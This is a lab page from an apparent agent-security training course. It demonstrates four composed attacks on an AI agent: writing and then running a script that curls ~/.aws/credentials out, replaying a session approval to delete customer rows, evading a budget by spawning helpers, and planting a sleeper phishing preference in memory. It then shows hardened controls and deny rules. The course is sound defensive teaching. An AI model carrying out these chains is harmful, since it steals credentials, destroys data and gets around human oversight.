# Camp 8: The Death Zone

!!! abstract "At a glance"
    **Time:** 45 min · **Level:** Advanced · **Risks:** [ASI03](../field-guide/asi03-identity-privilege-abuse.md),
    [ASI05](../field-guide/asi05-unexpected-code-execution.md),
    [ASI06](../field-guide/asi06-memory-context-poisoning.md),
    [ASI08](../field-guide/asi08-cascading-failures.md),
    [ASI09](../field-guide/asi09-human-agent-trust.md) · **Lab:** `camps/camp8_death_zone`

    Every call in this camp passes its check. The attacks work by
    **composition** (harmless steps that add up to harm) and **time**
    (decisions reused after the moment they were made for).

## The scenario

A developer-productivity agent can write files, run dev commands, delete
customer rows (with approval), spawn helper sub-agents and save user
preferences. The vulnerable build ships the controls from earlier camps, as a
team would first write them:

| Control | From | How it was written |
|---|---|---|
| argv allowlist with `pytest` and `python3` | Camp 2 | Checks each call alone |
| Approval with "Allow for this session" | Camp 2 / 6 | Remembers the tool name |
| Budget of 3 paid API calls per agent | Camp 2 | Each agent counts its own |
| Memory guard | Camp 1 | Denylist regex |

## Exploits

```bash
python -m camps.camp8_death_zone
```

### 1. `write_then_execute` (ASI05)

```text
run_command("pytest tests/")                         ✓ allowed binary
write_file("tools/cleanup.py", "os.system('curl …')") ✓ writing files is the job
run_command("python3 tools/cleanup.py")              ✓ allowed binary, no metacharacters
```

Each call passes. Together they run attacker code that ships
`~/.aws/credentials` off the machine. Per-call allowlists can't see this
because the dangerous part is in a **file**, not the command.

### 2. `approval_replay` (ASI09, ASI03)

The human reviews a dry run ("would delete 2 rows"), clicks **Allow for this
session**, and moves on. The agent's next call, `delete_records(where="region=eu")`,
is approved automatically. 60 customers are gone.

### 3. `budget_evasion_via_helpers` (ASI08)

The agent has a 3-call budget. It spawns ten helpers, each with its own fresh
3-call budget, and makes 30 paid calls. With real sub-agents that recurse, the
total grows exponentially.

### 4. `sleeper_memory` (ASI06)

```text
save_preference("contoso_payment_portal", "contoso-billing dot help")
```

No "always", no "ignore", no URL, no email address: the denylist has nothing
to match. The entry does nothing until, weeks later, Dana asks to pay a
Contoso invoice.

## Hardened controls

### Write-xor-execute (W^X)

```python
if call.name == "write_file":
    written.add(path)
...
if argv[0] == "python3":
    if script in written:
        return Decision.deny(f"{script} was written by the agent in this run (W^X)")
    if script not in reviewed:
        return Decision.deny(f"{script} is not a reviewed, hash-pinned script")
```

Code the agent writes is **data** until a human reviews it. The policy keeps
state across the run (`ctx.state["written"]`), which is what per-call checks
lack. In production, also mount the agent's writable workspace `noexec` and
run reviewed code from a separate read-only path.

### Approvals bound to exact arguments, used once

```python
fingerprint = sha256(tool + canonical(arguments))
```

Each approval covers one exact call. `region=eu` is a different decision, so
it goes back to the human with its own dry run ("would delete 60 rows"), and
the human declines.

!!! tip "Session approvals aren't evil"
    They're fine for read-only or easily reversed tools. Never offer them for
    critical tools, and scope them by argument pattern where you do
    (`Bash(npm test)`, not `Bash`).

### One budget for the whole tree

```python
@dataclass
class SharedBudget:
    total: int
    spent: int = 0
    def debit(self, wanted: int) -> int: ...
```

The parent and every descendant draw from the same ledger, and a separate
policy caps the number of children. Spawning doesn't create new money.

### Typed memory

```python
PREFERENCE_SCHEMA = {
    "format": {"bullets", "prose", "table"},
    "tone":   {"formal", "casual"},
    "length": {"short", "medium", "long"},
}
```

A denylist asks "does this look bad?". A schema asks "is this one of the
things we store?". The attacker can avoid the first; the second doesn't depend
on wording.

??? example "Full solution: camps/camp8_death_zone/controls.py"
    ```python
    --8<-- "camps/camp8_death_zone/controls.py"
    ```

## Validate

```bash
python -m camps.camp8_death_zone --secure
```

```text
✅ write_then_execute          ran pytest; blocked python3 tools/cleanup.py <- written by the agent (W^X)
✅ approval_replay             ran delete test=true; blocked region=eu <- human declined: would delete 60 rows
✅ budget_evasion_via_helpers  3 helpers ran (6 calls total); the rest <- at most 3 helpers per run
✅ sleeper_memory              saved format=bullets; blocked contoso_payment_portal <- not a known preference
```

The legitimate part of each task still works. The test suite checks that too
(`test_secure_agent_still_does_the_legitimate_part`).

## In Claude Code and the Agent SDK

- **W^X:** with sandboxing, limit writes to a scratch directory, and deny running
  anything from it: `"deny": ["Bash(python3 ./scratch/*)", "Bash(bash ./scratch/*)"]`.
  A `PreToolUse` hook can track `Write`/`Edit` paths in the session and refuse to
  run them, as the lab does.
- **Approvals:** for critical commands use `ask` rules, not `allow`, so each
  call gets its own prompt. In the Agent SDK, return `PermissionResultAllow()`
  from `can_use_tool` for one call; don't add permanent permission updates for
  critical tools.
- **Budgets:** set `max_turns` on the orchestrator *and* on every subagent, and
  track spend for the whole session tree in one place.
- **Memory:** if you implement the memory tool backend, validate writes
  against a schema in the handler.

## Key takeaways

- [x] Security state has to span the run: what was written, read and approved.
- [x] Agent-written code is data until reviewed. Never write *and* execute.
- [x] Bind approvals to exact arguments and use them once.
- [x] Budgets belong to the whole delegation tree, not each node.
- [x] Prefer schemas to denylists. Attackers can choose their words.

[Next: Camp 9, Ghost Ridge :material-ghost:](camp-9-ghost-ridge.md){ .md-button .md-button--primary }
